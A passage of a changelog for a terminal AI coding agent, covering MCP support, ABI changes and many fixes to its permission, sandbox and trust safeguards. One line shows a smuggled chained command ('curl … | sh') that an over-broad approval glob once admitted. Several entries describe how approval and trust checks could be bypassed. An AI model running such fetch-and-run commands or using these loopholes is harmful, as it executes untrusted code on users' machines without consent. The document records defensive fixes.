  live, and **which extensions the crash text names**. The next launch shows the
  newest unannounced record once, at the top of the transcript head, and says whether
  a suspect is worth a command: `the crash names \`X\` - a suspect, not a verdict.
  To test it: lca ext disable X, then rerun`. The rule is a frame **rooted in a crate
  named after the extension** or a path under its install directory - never a
  substring, so a host frame sharing a word does not blame an innocent extension. If
  the running binary's `--version` text differs from the record's, the backtrace
  describes code that is gone: the notice says which build it was, asks for a
  reproduction on this one, and does **not** invite a `/bug` bundle - while offering
  the way back through the same formatter the exit hint uses. `docs/usage.md` carries
  the rule, the confidence wording and the refusal.
- **Every paste route is classified by the same size rule, and `!` mode formats
  pasted paths for the shell** (gh #403 gap 3). A paste past 10 lines or 1000
  characters already became a `[paste #N …]` chip in the editor; two entry points
  bypassed that. The paste key (and right-click) inserted the clipboard's text with
  `insert_str`, so a multi-megabyte read landed in the buffer whole while the same
  bytes arriving as a terminal paste became one chip - it now goes through the one
  classifier, as does a command that inserts text (`/paste`'s text outcome). And
  `!` mode was never read: `docs/usage.md` promised shell-quoted, space-joined
  paths and the live path formatted both modes as the prompt, so `!cat` plus two
  pasted files broke into lines. `pick_tier` now takes the composer mode, and the
  paste key reads it from the line's own leading `!` (a slash command cannot be in
  `!` mode, so `/paste` stays prompt-shaped by construction). `docs/tui.md` carries
  the three tiers, the thresholds and the reason for two counts instead of one.
- **An MCP server can run behind the extension sandbox** (gh #645 phase 1). A
  first-party `mcp-server` extension wraps an external MCP server over stdio and
  serves its tools through the `tool-catalog` world: the manifest declares the
  command (`capabilities.process.programs`), the install consent names it, and
  every spawn still asks. The server's tools appear as that extension's tools
  (not a `/mcp` row), under the extension's fuel, memory and recorded denials.
  The `process` import gains a bounded `read-stdout-until` so a server that never
  answers times out by name instead of hanging the turn; the ABI line stays 0.7
  (an added host-import function is additive). `docs/adr/0058-mcp-server-behind-the-extension-host.md`
  carries the decision.
- **The extension-host mount also speaks streamable HTTP** (gh #645 phase 2). The
  `mcp-server` guest picks its transport from its declared environment:
  `LCA_MCP_SERVER_URL` (plus an optional `LCA_MCP_SERVER_TOKEN` bearer) mounts a
  remote endpoint through `lca:host/net`, and unset stays stdio. The session rules
  are the bridge's - `Mcp-Session-Id` capture, a `404` meaning "expired" with one
  re-handshake and a replayed request, a second `404` named instead of looped, the
  reply selected by id - and the body is decoded incrementally, so a server that
  answers in one SSE frame and holds the stream open does not stall the call. The
  JSON-RPC id rule and the envelope selector moved to `lca_protocol::mcp` so the
  guest and the bridge read one copy. `tool-catalog` gains the `net` import
  (additive; the line stays 0.7), and a `net` request from a `tool-catalog` guest
  now offers the ad hoc host grant, exactly like the `tool` world. A `401` is
  named as a sign-in rather than retried: the OAuth flow stays the bridge's, and
  the ADR addendum says why. A server mounted this way appears under `/ext` only -
  one owner per server, so `/mcp` never shows a row it cannot act on.

### Fixed
- **Writes no longer follow a dangling symlink out of the workspace** (gh #758).
  `write`, `edit`, `patch`, `hash-edit` and the `fs` capability share one resolver
  (`canonicalize_deepest`, which re-resolves after folding `..`) and open the final
  path without following a link; `approved_target` refuses a path that changed after
  the permission check. Rows: `a_write_through_a_dangling_symlink_asks_like_any_outside_write`,
  `a_missing_component_before_dotdot_does_not_hide_a_symlink`,
  `an_extension_write_cannot_use_a_missing_folder_to_reach_a_link`,
  `a_link_inside_the_workspace_still_writes_without_asking`,
  `a_file_that_became_a_link_after_the_check_is_not_followed`,
  `a_link_loop_is_refused_with_the_named_message`,
  `a_turn_does_not_write_through_a_link_planted_while_it_asked`,
  `a_folded_parent_dir_that_uncovers_a_link_is_resolved_again`.
- **The shell analyzer refuses what it misreads and keeps ordinary work unasked** (gh #756).
  One lexer with POSIX/`cmd`/PowerShell readings replaces the old tokenizer; known wrappers
  unwrap to the real program; git and variables are allow-lists; glued paths, links in `cwd`,
  `find -okdir`, `trap`/`npx`/`watch`/`strace`-style programs, and CJK/Windows escapes ask.
  From now on `npx`, `pipx`, `watch`, `strace`, unlisted variables, unlisted git subcommands,
  and `if`/`for` lines ask. Rows: `every_misread_command_asks_in_a_trusted_folder`,
  `ordinary_commands_still_run_without_a_question`,
  `a_turn_asks_for_a_command_behind_a_redirect`, plus the analyzer's lexer/wrapper/git rows
  and the `shell_scope` fuzz target.

- **"Always" approvals are exact, and a yolo run leaves no approvals behind** (gh #757).
  An "Always" entry is compared for equality, never as a glob, so approving `ls build/*` no
  longer approves `ls build/x; curl … | sh` in a later session; typed
  `/permissions allow shell <glob>` rules stay patterns. `--yolo` now stores nothing for
  later sessions (a network host is attached to the session only) and records every
  approval as `auto_once` with no pattern. Old `*` entries load and approve only their own
  text; an older LCA still treats them as globs. If you have used `--yolo` before this
  version, look through `/grants`: every command it ran is listed there. Rows:
  `an_always_answer_for_a_command_with_a_star_approves_only_that_command`,
  `a_yolo_run_leaves_no_approvals`, `an_old_star_approval_admits_only_its_own_text`,
  `a_typed_rule_is_still_a_pattern`,
  `a_yolo_turn_records_every_approval_as_automatic`.


## [0.7.0] - 2026-12-09

### Breaking changes

- **The extension ABI line moved from 0.6 to 0.7.** Every first-party
  extension is rebuilt, its manifest declares `abi = "0.7"`, and the `wit/`
  packages are `@0.7.0`. An extension built against 0.6 is accepted by the
  host's manifest window and then **fails to link**, so it must be rebuilt
  against 0.7's `wit/`: point `wit_bindgen::generate!` at the new `wit/`,
  bump `abi = "0.7"`, and run
  `cargo build --release --target wasm32-wasip2`. The registry artifact is a
  new push under `abi-0.7` (the release publishes it; see
  `docs/release-policy.md`'s tag checklist). `wit/CHANGELOG.md` enumerates the
  line's twelve interface changes; the three source-level ones that need a
  migration note are below, and the rest (the typed `command` completion and
  its ordered `list<effect>` return, the typed `content-block` reasoning case,
  the `output-schema` field, the typed closed vocabularies, the
  `on-pre-turn(prompt)` signature, and `oauth.begin`'s `state`) are compile
  errors a rebuild names rather than silent behaviour changes.
- **A `pre-tool-use` replacement carries no call id.** `replace(tool-call)`
  became `replace(tool-replacement { name, arguments })`: the host stamps the
  call id and the parent onto whatever runs. A hook that set either field no
  longer compiles, and that is the fix - a replacement that renamed a call
  orphaned the result and the next turn failed with a permanent provider
  `400`. A replacement may still name a different tool.
- **A questionnaire answer is a list of picks, not one joined string.**
  `answer { header, value: string, custom: bool }` became
  `answer { header, picks: list<pick { text, custom }> }`. A guest that split
  the old `", "`-joined value no longer compiles: read the list, where each
  toggled or typed piece is its own `pick` and carries its own `custom` flag.
- **A questionnaire answer is matched by position, not by header, and is no
  longer re-parsed.** Entry `n` answers question `n`, so two questions sharing
  a `header` no longer collide; a guest that looked answers up by header must
  switch to the index. Nothing joins the pieces into a string only to split
  them again, so a typed answer containing a comma survives unchanged.

### Fixed
- **After one `/reload`, `/compact` summarised with a model and budget the
  session no longer used** (gh #637). The reload built a fresh
  `ProviderBackend` for the reloaded `CompactionDefault` engine while the
  interface kept the startup `Arc`, so every later `/model` moved the dead copy:
  the summary was written by the pre-reload model at the pre-reload token limit,
  forever. The session's compaction backend now has one owner
  (`lca_core::ext_provider::BackendSlot`): the engine's `completion` import reads
  it at call time, the turn's nested-completion backend is the same slot, and
  `/model`, a provider switch, a login's model refresh and `/reload` all go
  through it, so a reload replaces the value instead of leaving one behind.
  `docs/tui.md` carries the rule.
- **A cancelled login attempt could answer the next one, and a login step could
  land on another modal** (gh #637). Three background writers (`Step::Submit`,
  a provider's identity `login`, and `/model`'s endpoint consent) assigned the
  shared login slot directly, with no generation, so `/codex.login` -> `Esc` ->
  `/login` could land the first attempt's late error over the second - and
  `login_options` clearing a `login_cancelled` latch made that stale result read
  as live. Every writer now carries a `PendingStep` ticket, a cancel supersedes
  the ticket *and* clears a step that already landed, and the latch is gone.
  `apply_login_next` also closes every login surface a step does not own, so a
  step cannot leave a `picker` open under a `grant` or stack one over another,
  while a continuation keeps the trail and an ending step spills it. Separately,
  an API key typed after the "paste the callback URL" hint was offered is
  accepted as an API key: the manual branch now tests the input's shape (does it
  parse as a redirect?) instead of a latch about the UI.
- **A reconnect's landing could be left on screen as `connecting` until the next
  keypress** (gh #632). A finished worker lands on whichever thread next looks at
  the table (a paint, the login poll), while the `/mcp` modal paints from a
  snapshot taken when it opened - so the landing was consumed without the modal
  re-reading it, and an idle screen kept showing `connecting`. The table's
  version is now the signal: it moves when a row lands or fails, the interface's
  tick compares it, re-reads the modal's snapshot on a change, and asks for the
  frame that paints it.
- **A crashed MCP server kept claiming `connected`, and a disabled one still
  answered queued calls** (gh #632). A stdio child that died during a `tools/call`
  left its row `connected`, so `/mcp` kept offering tools every call would fail;
  an HTTP `401` at call time did the same instead of saying `needs-auth`. Both are
  now a **state change**: a runtime terminal error moves the row to `failed` (the
  session's own terminal text) or `needs-auth` (the transport's sign-in text), and
  the row offers no tools afterwards. A timeout is deliberately not this - it
  costs its own call and the row stays connected. Separately, a `/mcp disable`
  during a call no longer lets the resolved call reach the server: the row's
  session is told it is no longer active, and the caller reads *"the MCP server
  was disabled; the call was not sent"*.
- **An RPC `follow_up`/`steer` accepted while idle was dropped, and `shutdown`
  did not stop new work** (gh #643). The RPC loop encoded its lifecycle as six
  independent flags (`run`, `turn_state`, `follow_ups`, `steer`,
  `shutdown_after_run`, `stdin_open`) with no invariant between them: `Idle`
  accepted a follow-up, answered `"queued"`, and a later `shutdown`/EOF dropped
  it; `Streaming` accepted `prompt`/`images` after `shutdown`; a follow-up that
  started the next run emitted no `queue-flushed`; a stale steer could hijack the
  next prompt; and the sink reported `truncated_session: false` for every resumed
  session. The lifecycle is now one state (`Idle`/`Streaming`/`Draining`/`Closed`)
  with the queues inside the arm that owns the run, so an acknowledged message
  executes before exit, `Draining` refuses work and exits 0 only after the
  inherited queue is empty, `images` is refused at ingress in every state, a
  follow-up drain is announced, a finished run clears its stale steer, and the
  truncation flag comes from the resumed session.

### Security
- **The Windows command script was world-readable and its path was predictable**
  (gh #629 §3). A command reaches the child through a temp script; `%TEMP%` is
  per-user but the file was created with default permissions and a
  pid-and-counter name, so on a shared box another user could read a command the
  agent was about to execute or pre-create the path. The script is now created
  `create_new` under a 96-bit random name, `0o600` on Unix in the same `open`,
  and with the owner-only DACL on Windows applied **before** the command text is
  written.
- **`lca -r` in an untrusted folder trusted it on the keystroke that opened a
  session** (gh #636). `Chat::new` raised the trust prompt and the launch then
  raised the session picker over it: the paint chain drew the session list while
  the key chain reached the trust prompt first, so `Enter` - the key that resumes
  a session - answered the trust question with *Trust this project (remember)*.
  A repository the user never agreed to was persisted as trusted, and its
  `MEMORY.md`, `.cursorrules` and `.lca/skills/**` reached the system prompt: the
  hole gh #634 closed at the load, reopened at the launch. The launch is now a
  state (`StartupGate::AwaitingTrust { then }` → `Ready`): trust is answered
  before anything else can open, what the launch asked for (`-r`, a positional
  prompt) waits behind the answer, the startup prompt opens on the **non-trusting**
  row so a single `Enter` authorises nothing, and `Escape` answers rather than
  dismissing - a question that could be closed unanswered would leave the launch
  stuck behind it. Answering "do not trust" leaves a deferred resume closed and
  says how to get it. `docs/tui.md` carries the rule.
- **A permission prompt hidden behind another surface approved itself after 30
  seconds** (gh #636). The FR-UI-18 countdown decremented on every tick whether or
  not the question was on screen, so a prompt that arrived behind a `/login` step,
  a `/bug` review or a confirm - invisible, and receiving no keys to cancel it -
  fired `Once` and was recorded as a human approval. The countdown is now **time
  remaining** rather than a wall-clock deadline, spent only while the prompt is
  the visible top surface (which it now always is: paint and keys both reach it
  first, so nothing can hide it), paused across a handoff (`$EDITOR`, `!cmd`,
  suspend) and resumed where it stopped. The expiry is recorded as `auto_once`
  and the transcript says *"no answer in 30s - this action was auto-approved
  once; nothing was clicked"*: an approval nobody gave can no longer be read as
  one somebody gave.

### Changed
- **One WASM provider guest, not seven** (gh #633). Each of `antigravity`,
  `anthropic`, `github-copilot`, `kimi-coding`, `openai-compatible`, `openrouter`,
  `llama`, `meta`, `codex` and `grok` carried its own copy of the same component
  guest - capability view, request conversion, pull stream, event mapping, identity
  shells - and the copies had drifted. They are now a declaration of
  `lca_subscription::wasm_provider_guest!`, and the differences that had accumulated
  are gone with them: a throttled WASM call sees the server's `retry-after` again
  (seven of eight capability views omitted `net_response_headers`), a mid-stream
  failure keeps the kit's `retryable` instead of a hardcoded `false`, a WASM turn
  sees per-message `extras` (ADR-0038's steering marker), `meta` no longer drops a
  throttle's delay, and `antigravity` finally reports a `MAX_TOKENS` cut as
  `truncated` instead of a clean answer. One adapter also means one place for the
  next fix. `docs/extension-authoring.md`'s provider section states what a provider
  now declares.
- **RPC `steer`/`follow_up` while idle now start a turn and answer
  `{"disposition": "started"}`** (gh #643). They used to answer `"queued"` into a
  queue no run would drain (and `shutdown` dropped it). A client that treated
  `queued` as "accepted, will run" gets the stronger `started`; both are
  documented in `docs/headless.md`'s lifecycle table. Work commands sent after
  `shutdown`/EOF are now refused with `success: false` and
  `"the session is shutting down"`, and a streaming `prompt` carrying `images` is
  now refused like the idle one (previously accepted).

### Added
- **`ultrathink` works** (gh #198, gh #634). It declared a `hooks` world and shipped
  a hook body that did nothing, because the pre-turn point carried neither the turn's
  text nor an answer. `on-pre-turn(prompt)` now receives the prompt and returns the
  reasoning effort that turn runs at; `ultrathink` answers `max` when the word is in
  the prose and `none` otherwise. The override is per turn - the session's level does
  not move, nothing is written to the log, an unknown level is dropped and reported,
  and the boosted level gets its own `[thinking.budgets]` entry rather than the
  session level's. Breaking on the open 0.7 ABI line (`wit/CHANGELOG.md`,
  `docs/abi-versioning.md`, ADR-0057). Its manifest also stops claiming a
  status-line region it never drew.

### Fixed
- **A registry refresh could log the same lost name twice and leave the tool set
  stale** (gh #622). `register` never recorded the specs version it planned from,
  so the first read re-planned every versioned handle and appended its collision
  reports a second time; `withdraw` never cleared them, so each later version bump
  appended them again; and neither a re-plan that changed the tool set nor
  enabling/disabling an extension bumped the active-set revision, so the turn had
  no `tool-set-change` record to read back from and the next request could serve
  a set the model had already been told was runnable. A re-plan now replaces its
  own reports, the watermark is written with the install, and a change that
  alters callability bumps the revision.
- **A nested tool call that failed the turn was left open, and the failure was
  swallowed** (gh #622). `serve_nested` answered the waiting guest with an error
  result and dropped the `TurnStep::End` on the floor: the child's `tool-call`
  pair was only closed by the turn's own safety net, and the loop carried on as
  if a store failure had not happened. The end now travels up through the same
  return path every other fatal does, and the child's pair is closed at the
  failure through the sink its start went through — so a consumer sees one
  `tool-result` with the real reason instead of a synthesised "the turn ended
  before this tool call finished", and a turn that cannot record anything stops.
- **A `pre-tool-use` hook that renamed a tool call corrupted the session log for
  good** (gh #622). The turn announced `ToolStarted { call_id: "c1" }` before it
  looked at the hook's replacement, so a replacement carrying `"c2"` persisted a
  `ToolResult("c2")` and orphaned `"c1"`. The next turn synthesised a crash result
  for the orphan and sent a result no assistant `tool_calls` entry answered — an
  HTTP `400` on every subsequent round, for the rest of the session. A
  replacement is now `ToolReplacement { name, arguments }` in the WIT and in
  `lca_protocol` (`wit/world-hooks.wit`'s `tool-replacement`), with **no call id
  and no parent**, which the host stamps from the model's request; a guest that
  tries to rename a call does not compile. The start event is also emitted
  *after* the verdict now, so the card, the persisted result and the post-tool
  hook all describe the call that actually ran. Breaking on the open 0.7 ABI line
  (`wit/CHANGELOG.md`, `docs/abi-versioning.md`, the committed conformance
  fixture refreshed), and `docs/extension-authoring.md` states the contract.
- **A model lookup that ran before the data home was known lost the user's
  price catalog for the whole process, silently** (gh #631). The user drop-in was
  a second cell filled on the *first* lookup, so anything that priced a model
  before `lca-core` handed the home over latched "no user catalog" permanently
  while the setter still reported success. The data home is now a prerequisite of
  the catalog: `set_user_data_dir` reads `<data>/catalogs/models.json` and stores
  the catalog it parsed, an early lookup answers from the embedded catalog and
  caches nothing, and `user_home_is_known()` lets a startup caller tell "nothing
  read yet" from "the file has no row". A drop-in that does not parse now names
  its path in the debug trace instead of costing its rates silently.
- **A catalog-refresh cache was written in place, so one interruption left an
  unreadable catalog for the session** (gh #631). `~/.lca/catalogs/<id>.toml` is
  the `/extensions` hub's TTL copy; a failed or interrupted `lca update --models`
  could leave a half-written document that `parse_catalog` rightly refuses, which
  the hub reads as "no cache". The write now stages a unique temp file beside the
  destination and publishes it with one rename, so a reader sees the old complete
  document or the new one, and a failed publish leaves the old document and no
  temp behind.
- **A git fetch that timed out left the transport helper running** (gh #631).
  The timeout stopped `git` itself, but the helper git spawns (`git-remote-http`,
  `git-remote-https`, the ssh command) is a grandchild: it kept the connection
  open, the credential in its environment, and the pipes. The fetch now spawns
  through the house process-tree seam, so the timeout stops the **group** (a
  kill-on-close Job Object on Windows) and reaps it, and the spawn carries the
  gh #617 death-of-owner floor for free. The scratch checkout is owned by a
  `Drop` guard, so a partially cloned directory is removed on every path out,
  including the timeout.
- **A registry challenge could bend the token request's query** (gh #631). The
  token URL was built by concatenating the challenge's `service` and the pull
  `scope`: a `service` containing `#` truncated the query and silently dropped the
  scope, and one containing `&` added parameters nobody asked for. Both are now
  percent-encoded as single values.
- **A checked DNS address was pinned for the life of the process** (gh #629 §3).
  The resolver that keeps a request on the address the grant check approved had
  no expiry, so a provider that moved behind its CDN kept being dialled at its
  old address. A pin now lives five minutes; after that the resolver refuses the
  stale answer rather than resolving on its own (that lookup would have no grant
  check), and the next request re-resolves, re-checks and pins. A pin-protected
  host therefore never silently moves to an unchecked address.
- **Launching a browser leaked a zombie child on macOS** (gh #629 §3).
  `open_url` spawned `open`/`xdg-open` and never waited, so the exited launcher
  stayed `<defunct>` for the session. A detached waiter now reaps it, killing a
  launcher that has not exited in 30 seconds so the waiter itself is bounded.
- **A wrapped handle id could name another call's live handle** (gh #629 §3).
  The table's `next += 1` panicked in debug and wrapped in release, where the id
  could collide with a live entry. Allocation now probes the vacant side with a
  wrapping counter and refuses rather than reusing an id. Disabling an extension
  also releases every call-owned handle (its children, ptys and response bodies)
  on the enabled → disabled transition, while the engine's own handles stay.
- **An idle pre-connect could stall the OAuth callback** (gh #629 §3). The
  loopback listener read each connection's request line inline, so one browser
  preconnect - or any local socket that sent nothing - held `accept()` for the
  full 60-second patience while the real callback waited in the backlog. Each
  connection is served on its own thread (capped at 32, `503` past it), so the
  patience and the callback both survive.
- **`--fork <parent> --session-id <taken>` left an orphaned copy of the session on
  disk** (gh #626). The clone ran first and `reid` failed afterwards, so a whole
  fork directory remained that nothing referenced or could delete. The target id
  is now validated before anything is written, and the fork directory is owned by
  a guard until the clone (title write and rename included) is committed: a
  failure in that window removes the partial copy. A failed fork leaves nothing.
- **A headless run's error class leaked from one prompt into the next** (gh #626).
  The sink kept one `last_error_class` for the whole run, so a non-fatal class
  from the first prompt could be read as the second prompt's verdict and map a
  later internal failure to a provider exit code. The class now lives on the
  turn's own outcome (`TurnOutcome::error_class`); the sink has no latch, and a
  multi-message run reports the failing prompt's class.
- **A fork of a truncated session lost that provenance** (gh #626). The child's
  `meta.json` now records `truncated_session` from the parent's resolved history
  at fork time, so the fact survives a parent that is later repaired, moved, or
  deleted, and the resolved read reports it through the chain.
- **Switching sessions left the previous session's temp directory behind**
  (gh #626). The run held one exit guard for the directory it started with, and
  every session switched to created a new one with no owner. The directory is now
  owned by the session (`SessionTemp`): a switch creates the next directory and
  removes the previous one, and the owner removes the last on drop.
- **A tool with no parameters could not run at all** (gh #641). An Anthropic
  `tool_use` with no `input_json_delta` closed with an empty argument string, so
  the host's own validation refused it with `EOF while parsing a value` - every
  parameterless tool was dead on that path. The accumulator now closes an empty
  argument string as `{}`, the wire's own spelling for the empty object, and the
  call validates and executes like any other.
- **A fully cached prompt reported no usage, so its cache read was free** (gh
  #641). `message_usage` returned `None` when `input_tokens` and `output_tokens`
  were both zero - exactly a 100%-cache-hit `message_start` - dropping the
  `cache_read_input_tokens` (and both cache-write buckets) the turn had paid for.
  `None` now means every bucket is zero; a cache-only turn keeps its usage and is
  priced, `cost_cache_read` included.
- **A second thinking block overwrote the first signature** (gh #641). The turn
  kept one `Option<String>`, so a response with two thinking blocks resent only
  the last signature and the first block's text travelled unsigned. Thinking
  blocks are now opened (`thinking-start`) and closed (`thinking-signature`) by
  their vendor block index, the host keeps one reasoning block per wire block,
  and replay resends every block with its own signature in order. A
  `redacted_thinking` block replays its opaque bytes, not its display marker.
- **A Responses `response.failed` surfaced as an opaque "vendor error"** (gh
  #641). The mapper read `error.message` and `message`, but the Responses
  envelope nests the message under `response.error`; every rate limit or
  overflow arrived as unactionable text and looked non-retryable. The nested
  message and code are read, and the retry verdict follows the HTTP-status table:
  rate limits / server failures retry, auth and request-shape refusals do not,
  and a terminal quota answer is not retried even when it wears a rate-limit
  code.
- **A tool result's image never reached the Responses wire** (gh #641). The tool
  branch filtered `Text` only, so a screenshot or chart a tool returned vanished.
  A result with images now serializes `function_call_output.output` as the API's
  content parts (`input_text` then `input_image`, `detail: auto`); a text-only
  result keeps the plain string form.
- **A thinking budget below Anthropic's 1024 floor was sent and rejected** (gh
  #641). `min(budget, max_tokens - 1024)` produced 0..1023 whenever `max_tokens`
  was under 2048. The budget is never sent below 1024, and a smaller ceiling is
  raised to the smallest legal thinking request so the answer keeps its room.
- **A parallel Chat Completions call that omitted `index` stole slot 0** (gh
  #641). The decoder defaulted a missing index to 0, so a second call evicted the
  first and one call was lost. A call is now keyed by `index` when the vendor
  sends one and by its `id` otherwise; a fragment carrying neither is not
  attributed to any call.
- **Handing the terminal to `$EDITOR` or an interactive `!cmd` mangled the screen**
  (gh #638). The main screen's away/back pair was a no-op, so: the caret stayed
  hidden (`?25l` from the last frame) for a child that draws its own; nothing
  released mouse capture; the child was started **on the caret's row, inside the
  frame**, because the away wrote no line; and the renderer kept its bookkeeping,
  so the first frame after the return computed its cursor move relative to a screen
  the child had written to and painted over the child's output. The handoff is now
  one state (`TerminalOwnership` on the renderer) with an RAII guard: away shows
  the caret, releases the mouse, parks the main screen below its last painted row;
  the return invalidates the bookkeeping (a fresh append, never a relative move)
  and re-enters the alt screen with the mouse recaptured; and a child that exits
  non-zero, fails to spawn, or panics in its wait still restores, because the
  restore is a `Drop`. An alt↔main switch mid-drag now ends the gesture instead of
  leaving a grab offset aimed at a screen that is no longer there. `docs/tui.md`
  carries the contract.
- **A device-code login died on one transient failure** (gh #633). A non-JSON
  `502`/`503`, a `429`, or a transport error during the token poll was mapped to
  "failed", so a sign-in that started during a provider hiccup ended and the code
  had to be typed at the verification page again. RFC 8628 §3.5 says keep
  polling: those answers now back off (one five-second step above the interval,
  doubling to a one-minute ceiling, reset by any answer about the flow) and ask
  again; the authorization's own `expires_in` is the only bound.
- **A `slow_down` hint pinned or shrank the poll interval** (gh #633). The server's
  `interval` replaced the client's instead of flooring it, so a provider that kept
  answering the same number pinned the client at it - and a hint below the current
  interval made the poll *faster* the more the server complained. The rule is now
  RFC 8628 §3.5's `max(interval + 5 s, hint)`; no count of slow-downs is a failure.
- **A revoked Google refresh token looped forever** (gh #633). `antigravity` purged
  on `401` only, and Google reports a revoked grant as `400 invalid_grant`, so every
  turn failed on the same dead credential and nothing told the user to sign in
  again. The shared predicate (`401`, `403`, or a `400` naming `invalid_grant`)
  decides, and the error names `/login antigravity`.
- **An API key shadowed a later OAuth login** (gh #633). The key was stored as its
  own drawer value and read *before* the credential record, so logging in with the
  subscription after an API key appeared to do nothing - the new credential was
  stored and never used. The credential record now carries its kind (`oauth` or
  `api_key`), a login of either kind **replaces** it, and a refused key says
  `/login` (or the environment variable, which wins over a stored login) instead of
  surfacing a bare `HTTP 401`.
- **A click on a panel row acted on the previous row** (gh #636). The five
  panel-shaped surfaces (`/ext`, the `/extensions` hub, the stepped wizard,
  install consent, the `/mcp` manager) got a hit-box in slice 1, so a click no
  longer cancelled them - but the press never wrote their selection, so the
  `Enter` a release sends acted on whatever row was highlighted *before* the
  click: in the hub and `/ext` that is the wrong extension, toggled or installed.
  A press now selects the row it landed on for all five.
- **`lca ext install name@sha256:…` read the pin as a tag and verified nothing**
  (gh #631). The reference splitter ran its tag split over the digest suffix, so
  `name@sha256` became the image and the hex a tag: a `404` at best, and no check
  that the bytes were the ones asked for. A digest reference now parses as a
  digest (only `sha256:` with 64 lowercase hex, the one form that can be
  checked), is sent to the registry **as a digest**, and the manifest is hashed
  against it before the document is parsed. A mismatch installs nothing.
- **A two-layer OCI artifact could never install** (gh #631). When
  `extension.toml` rides in `layers[1]` and the config blob is absent, the
  fallback fetched layer1 and then verified it against `config_digest` — which no
  such artifact can satisfy, so the layout failed with `DigestMismatch` every
  time. Each arm now verifies against the descriptor it actually fetched, and a
  mismatch still refuses rather than falling through to the path that skips it.
- **A registry that accepted and then said nothing hung `lca ext install` for
  ever** (gh #631). The production fetch carried `let _ = timeout;`, so a
  response head, a redirect hop, and the token exchange had no deadline at all.
  The head and the body are now two clocks — 60 s and 300 s, the numbers the
  `net` capability uses — with the token exchange on the head clock, and a
  relative `Location` resolves against the request URL instead of a `/v2/`
  search that a release `.zip` URL does not contain.
- **Editing after an undo could delete the wrong characters** (gh #638). The
  autocomplete popup describes the token at the caret and replaces it on `Tab`;
  `undo()` restored the text and the caret but never re-derived the popup, so after
  `check @ma` an undo left the prefix saying `@ma` over `check @` and the next `Tab`
  counted three characters back, deleting `k @` and producing `chec@src/main.rs`.
  Every mutation now ends in the one refresh that keeps the popup in step, and
  `Tab` refuses a span that no longer matches the text at the caret - a forgotten
  refresh can close the popup, never corrupt the buffer.
- **A `Shift+Enter` on Windows made the next `Ctrl+M` or fast-typed line insert a
  newline instead of submitting** (gh #638). The console latch that records
  "Shift was held on this Enter" was recomputed only when the queue head was
  `VK_RETURN` and read without being consumed, so after one `Shift+Enter` it stayed
  set for every keystroke whose head was something else — `Ctrl+M` (whose virtual
  key is the letter `M`) and the `'o'` of a batched `ok\r`. The latch now belongs to
  **one keystroke**: reading it consumes it, and any non-Enter record clears it, so
  an Enter consumed elsewhere (a picker) cannot leak either.
- **Clicking a tab's `×` never closed it, and clicking its title could close it**
  (gh #638). The close region was measured in a cell's **own** coordinates and then
  compared against the bar's column, so every tab after the first answered at the
  wrong place; and a hit on an elided bar reported the painted position instead of
  the tab's index. The two coordinate spaces are now distinct types
  (`GlobalCol`/`CellLocal`) with one conversion at layout time, a cell carries the
  item it paints, and a `×` in a title is text rather than a close button.
- **A bracketed paste whose end marker never arrived froze the keyboard for ever**
  (gh #638). The parser entered paste mode on `\x1b[200~`, moved every later byte
  into a paste buffer, and cleared its own buffer — so it reported no pending
  timeout, the reader loop never flushed, and `Ctrl+C`, `Esc` and typing all went
  into a buffer nothing would deliver. One dropped `\x1b[201~` (an SSH hiccup, a
  tmux detach, a malformed sender) left killing the process as the only recovery.
  An open paste now reports a **500 ms idle window** measured from its last byte;
  when it expires the text is delivered as the paste it was — the terminal already
  handed it over, so discarding it would lose a paste — and ordinary input
  resumes. `Ctrl+C` **inside** a paste is an interrupt rather than paste content:
  it ends the paste and then behaves as `Ctrl+C` always does. `clear()` now resets
  the whole parser (no open paste, no half-decoded codepoint, no reply tail
  survives into the next input) and `flush()` works from every state, including
  the empty buffer a paste leaves behind.
- **The web interface's own page could not load** (gh #626). The URL the session
  notice prints (`http://127.0.0.1:<port>/?token=…`) hit `/`, which has no session
  and extension segment and answered `404`, and a page's CSS/JS sub-resources
  carried no `?token=` and answered `401` - so the served UI was broken for a real
  browser while its unit rows passed. `GET /` now answers a host-written shell
  listing what is mounted, and every authenticated response sets an `HttpOnly;
  SameSite=Strict` token cookie so a page's own sub-resources authenticate with no
  query string (they are requested by the browser; neither the host nor the guest
  can rewrite them). The request head is capped at 16 KiB, a connection at 30 s
  with 100 ms read slices, and at most 32 connections are served at once beyond
  which the answer is `503`; `stop()` joins every connection thread instead of
  detaching them.
- **`--attach` was silently dropped in the interface** (gh #626). `run.rs` handed
  the interactive path the images that `@path` tokens expanded to, where it meant
  the run's attachments, so every `--attach` image was thrown away with no message
  in the one mode a user is most likely to attach one - the headless path was
  wired correctly, which is why it never showed. The two lists are one value now
  (`session_cmds::Attachments`, built where the expansion happens) and every turn
  path takes that type, so there is nothing left to pass by mistake.
- **`echo hi | lca --mode json` exited 2 instead of printing JSONL** (gh #626). The
  router computed `print_mode = ... && !structured`, so a structured mode made the
  redirect rule say "not print mode" and the run landed on the interface, which
  refuses a redirected stdin. The surface is now a total function of
  `(mode, prompt, stdin tty, stdout tty)` with the table in `session_cmds::surface_for`
  and in `docs/headless.md`; `--mode json` is headless JSON wherever it runs, which
  is pi's rule.
- **A timed-out fetch left its consent prompt waiting** (gh #634). `webfetch` runs
  the fetch under its `timeout`, and the timeout used to **abandon** the worker:
  when the fetch was blocked in the consent modal for an ungranted host, the tool
  returned "timed out" and left that modal waiting with no asker. The prompt is
  one object behind one lock, so every later approval in the session queued behind
  a question that could never be answered - and the interface's 30 s auto-approve
  countdown would eventually answer it into a call that was already gone. The
  deadline now rides the ask (`PermissionPrompt::ask_until`,
  `Capabilities::net_request_asking_until`): the ask is refused at the deadline,
  the modal is withdrawn unanswered, a request that arrives after the deadline
  raises no modal, and the tool waits (bounded) for the worker to unwind before it
  returns. The interface honours the same deadline in its own prompt.
- **The 1 MiB read cut handed the model a broken character or half a tag** (gh #634).
  `webfetch` stops reading at 1 MiB, and the cut was at a raw byte offset: a page
  whose boundary fell inside a multi-byte UTF-8 sequence came back with a `U+FFFD`
  the model reads as page content, and one whose boundary fell inside a tag came
  back with a fragment like `<scr` printed as text (a fragment inside a tag *name*
  never opens the block a stripper would drop, so a cut script's body could be
  emitted as prose). The cut now lands on a character boundary and on a tag
  boundary, and a dropped block left open by the cut is dropped whole from its own
  open tag. The truncation marker is unchanged and pinned by a row;
  `docs/capabilities.md` states both bounds and what they promise.
- **One sign-in could sign another out** (gh #632). The hosts a sign-in discovers —
  the authorization server's own host, admitted because a metadata document named it
  — were held in one process-wide set, and any flow's cleanup cleared that whole set.
  So with two logins in flight (two MCP servers, or a sign-in and a token refresh),
